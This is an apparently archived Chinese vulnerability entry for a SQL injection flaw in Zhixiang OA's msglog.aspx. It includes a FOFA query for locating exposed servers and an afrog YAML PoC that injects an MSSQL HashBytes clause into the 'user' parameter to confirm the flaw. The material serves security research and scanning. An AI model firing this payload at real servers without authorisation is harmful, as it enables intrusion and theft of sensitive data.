---
title: 'zhixiang-oa-msglog-aspx-sql-inject: 致翔OA msglog.aspx SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 致翔OA msglog aspx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zhixiang-oa-msglog-aspx-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/ZyEvBvzuHKdBc0YR5pKUEUvnDc6BrWFyTPGrxfGLtqggDSAhkEHWXUgj4XK9G6mPYe8LCw2v_B9g9lNsQ-aFQfHmPBbo7suCMw7lCVvJMyEpZ5hWsWnYpcKFhGM
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E7%BF%94OA-msglog.aspx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/xiaofengdada/article/details/124539326
- https://avd.aliyun.com/detail?id=AVD-2022-1343459
- https://github.com/xanszZZ/ZX_sqlPOC
- https://www.ddpoc.com/DVB-2021-1838.html
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0124012
- https://www.saury.net/1485.html
---

# zhixiang-oa-msglog-aspx-sql-inject: 致翔OA msglog.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZyEvBvzuHKdBc0YR5pKUEUvnDc6BrWFyTPGrxfGLtqggDSAhkEHWXUgj4XK9G6mPYe8LCw2v_B9g9lNsQ-aFQfHmPBbo7suCMw7lCVvJMyEpZ5hWsWnYpcKFhGM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：致翔OA msglog aspx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

致翔OA msglog.aspx文件存在SQL注入漏洞，攻击者通过漏洞可获取敏感信息。fofa：app="致翔软件-致翔OA"

## PoC

```yaml
id: zhixiang-oa-msglog-aspx-sql-inject

info:
  name: 致翔OA msglog.aspx SQL注入漏洞
  author: zan8in
  severity: high
  verified: false
  description: |
    致翔OA msglog.aspx文件存在SQL注入漏洞，攻击者通过漏洞可获取敏感信息。
    fofa：app="致翔软件-致翔OA"
  reference:
    - https://mp.weixin.qq.com/s/wDiwf3QjUkYfKlOHL8G-Qg

set:
  randstr: randomLowercase(28)
  md5str: md5(randstr)
rules:
  r0:
    request:
      method: GET
      path: /mainpage/msglog.aspx?user=1'+and+(SELECT+sys.fn_sqlvarbasetostr(HashBytes('MD5',+'{{randstr}}')))%3d1+--
    expression: response.status == 500 && response.body.bcontains(bytes(md5str))
expression: r0()
```

独立文件：[`pocs/2025/2025_zhixiang-oa-msglog-aspx-sql-inject-致翔oa-msglog-aspx-sql注入漏洞.yaml`](../../pocs/2025/2025_zhixiang-oa-msglog-aspx-sql-inject-致翔oa-msglog-aspx-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zhixiang-oa-msglog-aspx-sql-inject.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E7%BF%94OA-msglog.aspx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/xiaofengdada/article/details/124539326
- https://avd.aliyun.com/detail?id=AVD-2022-1343459
- https://github.com/xanszZZ/ZX_sqlPOC
- https://www.ddpoc.com/DVB-2021-1838.html
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0124012
- https://www.saury.net/1485.html
